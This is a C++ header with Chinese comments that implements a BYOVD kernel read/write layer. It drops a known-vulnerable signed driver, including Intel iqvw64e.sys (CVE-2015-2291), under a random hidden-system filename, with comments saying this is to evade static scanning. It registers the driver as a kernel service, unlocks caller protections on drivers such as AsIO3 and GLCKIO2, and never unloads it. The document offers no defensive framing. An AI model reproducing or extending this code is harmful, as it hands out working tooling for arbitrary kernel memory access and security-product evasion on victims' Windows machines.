// KernelRw.h - 内核任意读写抽象层（BYOVD provider 接口 + 基类 + 回退链）
#pragma once

#include "../common.h"
#include <vector>
#include <random>
#include <fstream>

namespace receipt {

// ============ 内核读写后端接口 ============
struct IKernelRw {
    virtual ~IKernelRw() = default;
    virtual const wchar_t* name() const = 0;
    virtual bool isLoaded() const = 0;
    virtual uint64_t ntoskrnlBase() const = 0;
    virtual std::wstring load() = 0;   // 空串=成功
    virtual void unload() = 0;
    virtual bool readMemory(uint64_t addr, void* buffer, uint64_t size) = 0;
    virtual bool writeMemory(uint64_t addr, const void* buffer, uint64_t size) = 0;
    virtual bool writeToReadOnlyMemory(uint64_t addr, const void* buffer, uint32_t size) = 0;
};

// ============ Provider 探测结果 ============
struct ProviderProbe {
    std::wstring name;
    std::wstring status;    // 已加载 / 就绪 / 缺文件
    std::wstring detail;
    std::wstring blacklist;
};

// ============ BYOVD provider 抽象基类 ============
class KernelRwProviderBase : public IKernelRw {
public:
    bool isLoaded() const override { return device_ != INVALID_HANDLE_VALUE && device_ != nullptr; }
    uint64_t ntoskrnlBase() const override { return ntoskrnlBase_; }

    // 子类实现
    virtual const wchar_t* devicePaths() const = 0;   // 返回 '\0' 分隔的多候选设备路径
    virtual bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) = 0;
    virtual const wchar_t* requiredFileName() const { return L""; }
    virtual const wchar_t* blacklistLevel() const { return L"无"; }
    virtual const wchar_t* description() const { return L""; }

    // 驱动 StartService 成功后、打开设备前调用；返回 false 表示加载失败（err 填原因）。
    // 带 trusted-caller 保护的驱动（如 AsIO3）在此执行解锁（注入签名进程注册 PID）。
    // 默认无操作（直接返回 true），不影响无保护驱动的现有行为。
    virtual bool postStartHook(std::wstring& err) { (void)err; return true; }

    // 打开设备成功后、解析 ntoskrnl 前调用；返回 false 表示加载失败（err 填原因）。
    // 用于「懒注册」型驱动（如 GLCKIO2）：打开设备后需先发注册 IOCTL（加密 PID 进白名单），
    // 之后才能 Map/Unmap。默认无操作。
    virtual bool postOpenHook(std::wstring& err) { (void)err; return true; }

    // 探测可用性
    ProviderProbe probe() {
        ProviderProbe p;
        p.name = name();
        p.blacklist = blacklistLevel();
        p.detail = description();
        if (isLoaded()) {
            p.status = L"已加载";
            wchar_t buf[64];
            swprintf_s(buf, L"ntoskrnl 0x%llX", ntoskrnlBase_);
            p.detail = buf;
        } else {
            std::vector<uint8_t> bytes;
            std::wstring err;
            if (getDriverBytes(bytes, err)) {
                p.status = L"就绪";
                p.detail = requiredFileName()[0] ? requiredFileName() : L"内嵌";
            } else {
                p.status = L"缺文件";
                p.detail = err;
            }
        }
        return p;
    }

    // 加载漏洞驱动
    std::wstring load() override {
        if (isLoaded()) return L"";

        // 治本（第二次加载防蓝屏）：先尝试直接打开已存在的设备（上一次加载的 BYOVD 驱动实例
        // 仍驻留内核，因 unload() 故意不停服务/不删服务）。若可打开，直接复用旧实例，跳过
        // CreateService + StartService，避免第二次加载同型号漏洞驱动触发其 DriverUnload 蓝屏。
        const wchar_t* dp = devicePaths();
        while (*dp) {
            std::wstring dpth = dp;
            HANDLE existing = CreateFileW(dpth.c_str(), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
            if (existing != INVALID_HANDLE_VALUE) {
                device_ = existing;
                ntoskrnlBase_ = findNtoskrnlBase();
                if (ntoskrnlBase_ != 0)
                    return L"";   // 复用旧实例成功
                CloseHandle(existing);
                device_ = INVALID_HANDLE_VALUE;
            }
            dp += dpth.size() + 1;
        }

        driverName_ = randomName();
        std::vector<uint8_t> driverBytes;
        std::wstring srcErr;
        if (!getDriverBytes(driverBytes, srcErr)) {
            unload();
            return srcErr;
        }

        wchar_t tmpDir[MAX_PATH] = {0};
        GetTempPathW(MAX_PATH, tmpDir);
        sysPath_ = std::wstring(tmpDir) + driverName_ + L".sys";
        {
            std::ofstream ofs(sysPath_, std::ios::binary);
            if (!ofs) return L"写入临时驱动文件失败";
            ofs.write(reinterpret_cast<const char*>(driverBytes.data()), driverBytes.size());
        }
        // 落地随机化：隐藏 + 系统属性，降低落盘文件被静态扫描/清理的概率
        SetFileAttributesW(sysPath_.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) { tryDelete(sysPath_); return L"OpenSCManager 失败（需管理员）"; }

        SC_HANDLE svc = CreateServiceW(scm, driverName_.c_str(), driverName_.c_str(), SERVICE_ALL_ACCESS,
            SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL,
            sysPath_.c_str(), nullptr, nullptr, nullptr, nullptr, nullptr);
        if (!svc) {
            DWORD e = GetLastError();
            CloseServiceHandle(scm);
            tryDelete(sysPath_);
            return L"CreateService 失败（错误码 " + std::to_wstring(e) + L"）";
        }

        if (!StartServiceW(svc, 0, nullptr)) {
            DWORD err = GetLastError();
            DeleteService(svc);
            CloseServiceHandle(svc);
            CloseServiceHandle(scm);
            tryDelete(sysPath_);
            if (err == 577) return L"驱动签名未通过（需测试模式）";
            if (err == 1275) return L"驱动被系统阻止（错误码 1275）：Microsoft 易受攻击驱动阻止列表或 HVCI 内存完整性已启用";
            return L"StartService 失败（错误码 " + std::to_wstring(err) + L"）";
        }

        // 保留服务句柄仅作记录；见 unload() 最终版注释——BYOVD 驱动一旦加载
        // 绝不卸载（不 STOP、不 DeleteService），避免触发 DriverUnload 蓝屏。
        svcHandle_ = svc;
        CloseServiceHandle(scm);

        // trusted-caller 解锁（AsIO3 等带保护的驱动）：在打开设备前执行。
        {
            std::wstring hookErr;
            if (!postStartHook(hookErr)) {
                unload();
                return hookErr.empty() ? L"驱动解锁失败" : hookErr;
            }
        }

        // 多候选设备名
        const wchar_t* p = devicePaths();
        while (*p) {
            std::wstring devPath = p;
            device_ = CreateFileW(devPath.c_str(), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
            if (device_ != INVALID_HANDLE_VALUE) break;
            device_ = INVALID_HANDLE_VALUE;
            p += devPath.size() + 1;
        }
        if (!isLoaded()) {
            unload();
            return L"打开设备失败（错误码 " + std::to_wstring(GetLastError()) + L"）";
        }

        // 懒注册解锁（GLCKIO2 等）：打开设备后、Map/Unmap 前发注册 IOCTL。
        {
            std::wstring openErr;
            if (!postOpenHook(openErr)) {
                unload();
                return openErr.empty() ? L"驱动注册失败" : openErr;
            }
        }

        ntoskrnlBase_ = findNtoskrnlBase();
        if (ntoskrnlBase_ == 0) {
            unload();
            return L"解析 ntoskrnl 基址失败";
        }
        return L"";
    }

    void unload() override {
        // 治本修复（最终版）：BYOVD 漏洞驱动一旦加载，绝不卸载。
        // Intel iqvw64e.sys（CVE-2015-2291）的 DriverUnload 有已知 bug，
        // 会调用 IoDeleteDevice(NULL) → 空指针 → 蓝屏。
        // 触发 DriverUnload 的所有路径都要切断：STOP、DeleteService 都会间接触发。
        // 正确做法：只关设备句柄，完全不碰服务，让驱动驻留到重启。
        if (device_ != INVALID_HANDLE_VALUE) { CloseHandle(device_); device_ = INVALID_HANDLE_VALUE; }
        // svcHandle_ / sysPath_ 故意不清理：保留服务与文件，避免触发 DriverUnload。
    }

protected:
    HANDLE device_ = INVALID_HANDLE_VALUE;
    std::wstring driverName_;
    uint64_t ntoskrnlBase_ = 0;

    static std::wstring randomName() {
        const wchar_t* chars = L"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> lenDist(10, 24);
        std::uniform_int_distribution<> charDist(0, 51);
        int len = lenDist(gen);
        std::wstring s;
        for (int i = 0; i < len; i++) s += chars[charDist(gen)];
        return s;
    }

    static void tryDelete(const std::wstring& path) {
        DeleteFileW(path.c_str());
    }

    // ntoskrnl 基址解析（NtQuerySystemInformation SystemModuleInformation）
    uint64_t findNtoskrnlBase() {
        using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(int, PVOID, ULONG, PULONG);
        auto ntQuery = reinterpret_cast<NtQuerySystemInformationFn>(Resolve(L"ntdll.dll", "NtQuerySystemInformation"));
        if (!ntQuery) return 0;

        ULONG needed = 0;
        ntQuery(11, nullptr, 0, &needed);
        if (needed == 0) return 0;

        std::vector<uint8_t> buf(needed);
        if (ntQuery(11, buf.data(), needed, &needed) != 0) return 0;

        uint32_t count = *reinterpret_cast<uint32_t*>(buf.data());
        for (uint32_t i = 0; i < count; i++) {
            size_t off = 8 + static_cast<size_t>(i) * 296;
            if (off + 0x28 + 256 > buf.size()) break;
            uint64_t imageBase = *reinterpret_cast<uint64_t*>(buf.data() + off + 0x10);
            const char* path = reinterpret_cast<const char*>(buf.data() + off + 0x28);
            std::string name(path);
            // 取 basename
            size_t slash = name.find_last_of("\\/");
            std::string base = (slash == std::string::npos) ? name : name.substr(slash + 1);
            if (_strnicmp(base.c_str(), "ntoskrnl", 8) == 0 || _strnicmp(base.c_str(), "ntkrnl", 6) == 0) {
                uint8_t mz[2] = {0};
                if (readMemory(imageBase, mz, 2) && mz[0] == 'M' && mz[1] == 'Z')
                    return imageBase;
            }
        }
        return 0;
    }

private:
    SC_HANDLE svcHandle_ = nullptr;
    std::wstring sysPath_;
};

} // namespace receipt
